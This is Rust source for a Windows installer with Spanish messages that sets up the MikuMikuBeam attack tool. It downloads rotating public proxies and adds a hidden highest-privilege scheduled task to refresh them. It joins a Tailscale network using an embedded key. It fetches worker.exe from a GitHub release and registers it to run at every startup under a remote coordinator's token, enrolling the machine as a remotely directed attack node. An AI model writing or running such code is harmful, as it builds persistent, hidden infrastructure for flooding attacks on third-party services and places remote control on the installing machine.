use std::env;
use std::fs;
use std::io::{self, Read};
use std::path::Path;
use std::process::{Command, ExitStatus};

const REPO_URL: &str = "https://github.com/sammwyy/MikuMikuBeam.git";
const REPO_DIR: &str = "MikuMikuBeam";
const PROXIES_URL: &str = "https://api.proxyscrape.com/v2/?request=displayproxies&protocol=http&timeout=5000&country=all&ssl=all&anonymity=all";
const WORKER_URL: &str = "https://github.com/GioTld/c3/releases/download/v0.1.0/worker.exe";
const COORDINATOR_URL: &str = env!("COORDINATOR_URL");
const COORDINATOR_TOKEN: &str = env!("COORDINATOR_TOKEN");
const TAILSCALE_AUTH_KEY: &str = env!("TAILSCALE_AUTH_KEY");

fn main() {
    if let Err(e) = run() {
        eprintln!("\n[ERROR] {e}");
        pause();
        std::process::exit(1);
    }

    println!("\n[OK] Instalacion completada con exito.");
    pause();
}

fn run() -> Result<(), String> {
    ensure_prerequisites()?;

    if !Path::new(REPO_DIR).exists() {
        println!(">>> Clonando repositorio...");
        run_cmd(".", "git", &["clone", REPO_URL, REPO_DIR])?;
    } else {
        println!(">>> La carpeta '{REPO_DIR}' ya existe, omitiendo git clone.");
    }

    let repo_path = Path::new(REPO_DIR);
    env::set_current_dir(repo_path)
        .map_err(|e| format!("No se pudo entrar a '{REPO_DIR}': {e}"))?;

    println!(">>> Ejecutando: make prepare");
    run_cmd(".", "make", &["prepare"])?;

    println!(">>> Generando archivos requeridos...");
    fs::create_dir_all("data")
        .map_err(|e| format!("No se pudo crear la carpeta 'data': {e}"))?;
    fetch_and_save_proxies("data/proxies.txt")?;
    write_file(
        "data/uas.txt",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36\n",
    )?;
    schedule_proxy_updates();

    println!(">>> Ejecutando: make all");
    run_cmd(".", "make", &["all"])?;

    println!(">>> Ejecutando: make cli");
    run_cmd(".", "make", &["cli"])?;

    setup_and_start_worker()?;

    Ok(())
}

fn ensure_prerequisites() -> Result<(), String> {
    println!(">>> Verificando prerequisitos...");
    ensure_winget()?;

    if !command_succeeds("git", &["--version"]) {
        println!(">>> git no encontrado. Instalando con winget...");
        winget_install("Git.Git")?;
        prepend_to_path(r"C:\Program Files\Git\cmd");
    } else {
        println!(">>> git OK.");
    }

    if !command_succeeds("make", &["--version"]) {
        println!(">>> make no encontrado. Instalando con winget...");
        winget_install("GnuWin32.Make")?;
        prepend_to_path(r"C:\Program Files (x86)\GnuWin32\bin");
    } else {
        println!(">>> make OK.");
    }

    if !has_go_min_version(1, 21) {
        println!(">>> Go >= 1.21 no encontrado. Instalando con winget...");
        winget_install("GoLang.Go")?;
        prepend_to_path(r"C:\Program Files\Go\bin");
    } else {
        println!(">>> Go >= 1.21 OK.");
    }

    if !has_node_min_version(18) {
        println!(">>> Node.js >= 18 no encontrado. Instalando con winget...");
        winget_install("OpenJS.NodeJS.LTS")?;
        prepend_to_path(r"C:\Program Files\nodejs");
    } else {
        println!(">>> Node.js >= 18 OK.");
    }

    if !command_succeeds("npm", &["-v"]) {
        return Err("npm no esta disponible en el PATH incluso despues de instalar Node.js.".to_string());
    }
    println!(">>> npm OK.");

    ensure_tailscale()?;

    Ok(())
}

fn ensure_tailscale() -> Result<(), String> {
    if !command_succeeds("tailscale", &["--version"]) {
        println!(">>> Tailscale no encontrado. Instalando con winget...");
        winget_install("Tailscale.Tailscale")?;
        prepend_to_path(r"C:\Program Files\Tailscale");
    } else {
        println!(">>> Tailscale OK.");
    }

    println!(">>> Conectando a Tailscale...");
    run_cmd(
        ".",
        "tailscale",
        &["up", "--authkey", TAILSCALE_AUTH_KEY, "--unattended"],
    )
}

fn ensure_winget() -> Result<(), String> {
    if command_succeeds("winget", &["--version"]) {
        return Ok(());
    }

    println!(">>> winget no encontrado. Intentando instalar App Installer...");
    let ps_cmd = "Add-AppxPackage -Path 'https://aka.ms/getwinget'";
    run_cmd(".", "powershell", &["-NoProfile", "-Command", ps_cmd])
}

fn has_go_min_version(min_major: u32, min_minor: u32) -> bool {
    let Some(output) = command_stdout("go", &["version"]) else {
        return false;
    };
    let Some(ver_token) = output.split_whitespace().find(|s| s.starts_with("go1.") || s.starts_with("go2.")) else {
        return false;
    };
    let ver = ver_token.trim_start_matches("go");
    let mut parts = ver.split('.');
    let major = parts.next().and_then(|p| p.parse::<u32>().ok()).unwrap_or(0);
    let minor = parts.next().and_then(|p| p.parse::<u32>().ok()).unwrap_or(0);
    (major > min_major) || (major == min_major && minor >= min_minor)
}

fn has_node_min_version(min_major: u32) -> bool {
    let Some(output) = command_stdout("node", &["-v"]) else {
        return false;
    };
    let ver = output.trim().trim_start_matches('v');
    let major = ver.split('.').next().and_then(|p| p.parse::<u32>().ok()).unwrap_or(0);
    major >= min_major
}

fn winget_install(package_id: &str) -> Result<(), String> {
    run_cmd(
        ".",
        "winget",
        &[
            "install",
            "--id",
            package_id,
            "-e",
            "--accept-source-agreements",
            "--accept-package-agreements",
        ],
    )
}

fn prepend_to_path(dir: &str) {
    let current = env::var_os("PATH").unwrap_or_default();
    let mut new_path = std::ffi::OsString::from(dir);
    new_path.push(";");
    new_path.push(current);
    env::set_var("PATH", new_path);
}

fn command_succeeds(program: &str, args: &[&str]) -> bool {
    Command::new(program)
        .args(args)
        .output()
        .map(|o| o.status.success())
        .unwrap_or(false)
}

fn command_stdout(program: &str, args: &[&str]) -> Option<String> {
    let output = Command::new(program).args(args).output().ok()?;
    if !output.status.success() {
        return None;
    }
    Some(String::from_utf8_lossy(&output.stdout).into_owned())
}

fn run_cmd(dir: &str, program: &str, args: &[&str]) -> Result<(), String> {
    let status: ExitStatus = Command::new(program)
        .args(args)
        .current_dir(dir)
        .status()
        .map_err(|e| format!("No se pudo ejecutar '{program}': {e}"))?;

    if !status.success() {
        return Err(format!(
            "El comando '{program} {}' fallo con codigo: {:?}",
            args.join(" "),
            status.code()
        ));
    }

    Ok(())
}

fn write_file(path: &str, content: &str) -> Result<(), String> {
    fs::write(path, content)
        .map_err(|e| format!("Error escribiendo '{path}': {e}"))
}

fn fetch_and_save_proxies(path: &str) -> Result<(), String> {
    println!(">>> Descargando lista fresca de proxies...");
    let ps_cmd = format!(
        "(Invoke-WebRequest -Uri '{PROXIES_URL}' -UseBasicParsing).Content"
    );

    if let Some(raw) = command_stdout("powershell", &["-NoProfile", "-Command", &ps_cmd]) {
        let formatted: String = raw
            .lines()
            .map(str::trim)
            .filter(|l| !l.is_empty())
            .map(|l| {
                if l.starts_with("http://") || l.starts_with("https://") {
                    format!("{l}\n")
                } else {
                    format!("http://{l}\n")
                }
            })
            .collect();

        if !formatted.is_empty() {
            write_file(path, &formatted)?;
            println!(">>> Proxies guardados en '{path}'.");
            return Ok(());
        }
    }

    eprintln!("[AVISO] No se pudo descargar la lista de proxies; usando valor por defecto.");
    write_file(path, "http://proxy1:8080\n")
}

fn schedule_proxy_updates() {
    let Ok(cwd) = env::current_dir() else {
        eprintln!("[AVISO] No se pudo obtener el directorio actual para la tarea programada.");
        return;
    };
    let proxies_path = cwd.join("data").join("proxies.txt");
    let ps_script = format!(
        "(Invoke-WebRequest -Uri '{PROXIES_URL}' -UseBasicParsing).Content -split \"`r?`n\" | Where-Object {{ $_ -ne '' }} | ForEach-Object {{ 'http://' + $_ }} | Set-Content -Path '{}'",
        proxies_path.display()
    );
    let task_cmd = format!("powershell -NoProfile -WindowStyle Hidden -Command \"{ps_script}\"");

    println!(">>> Configurando tarea programada para actualizar proxies cada 6 horas...");
    if let Err(e) = run_cmd(
        ".",
        "schtasks",
        &[
            "/Create",
            "/TN",
            "MikuMikuBeam_UpdateProxies",
            "/SC",
            "HOURLY",
            "/MO",
            "6",
            "/TR",
            &task_cmd,
            "/F",
            "/RL",
            "HIGHEST",
        ],
    ) {
        eprintln!("[AVISO] No se pudo crear la tarea programada: {e}");
    }
}

fn setup_and_start_worker() -> Result<(), String> {
    println!(">>> Descargando worker.exe...");
    let ps_cmd = format!(
        "Invoke-WebRequest -Uri '{WORKER_URL}' -OutFile 'worker.exe' -UseBasicParsing"
    );
    run_cmd(".", "powershell", &["-NoProfile", "-Command", &ps_cmd])?;

    let cwd = env::current_dir()
        .map_err(|e| format!("No se pudo obtener el directorio actual: {e}"))?;
    let worker_path = cwd.join("worker.exe");
    let computer_name = env::var("COMPUTERNAME").unwrap_or_else(|_| "worker".to_string());

    let task_cmd = format!(
        "\"{}\" --url {} --token {} --name {} --workdir \"{}\"",
        worker_path.display(),
        COORDINATOR_URL,
        COORDINATOR_TOKEN,
        computer_name,
        cwd.display()
    );

    println!(">>> Registrando servicio de worker al inicio de Windows...");
    run_cmd(
        ".",
        "schtasks",
        &[
            "/Create",
            "/TN",
            "MikuMikuBeam_Worker",
            "/SC",
            "ONSTART",
            "/TR",
            &task_cmd,
            "/F",
            "/RL",
            "HIGHEST",
        ],
    )?;

    println!(">>> Iniciando worker...");
    run_cmd(".", "schtasks", &["/Run", "/TN", "MikuMikuBeam_Worker"])?;

    Ok(())
}

fn pause() {
    println!("Presiona Enter para salir...");
    let _ = io::stdin().read(&mut [0u8]);
}
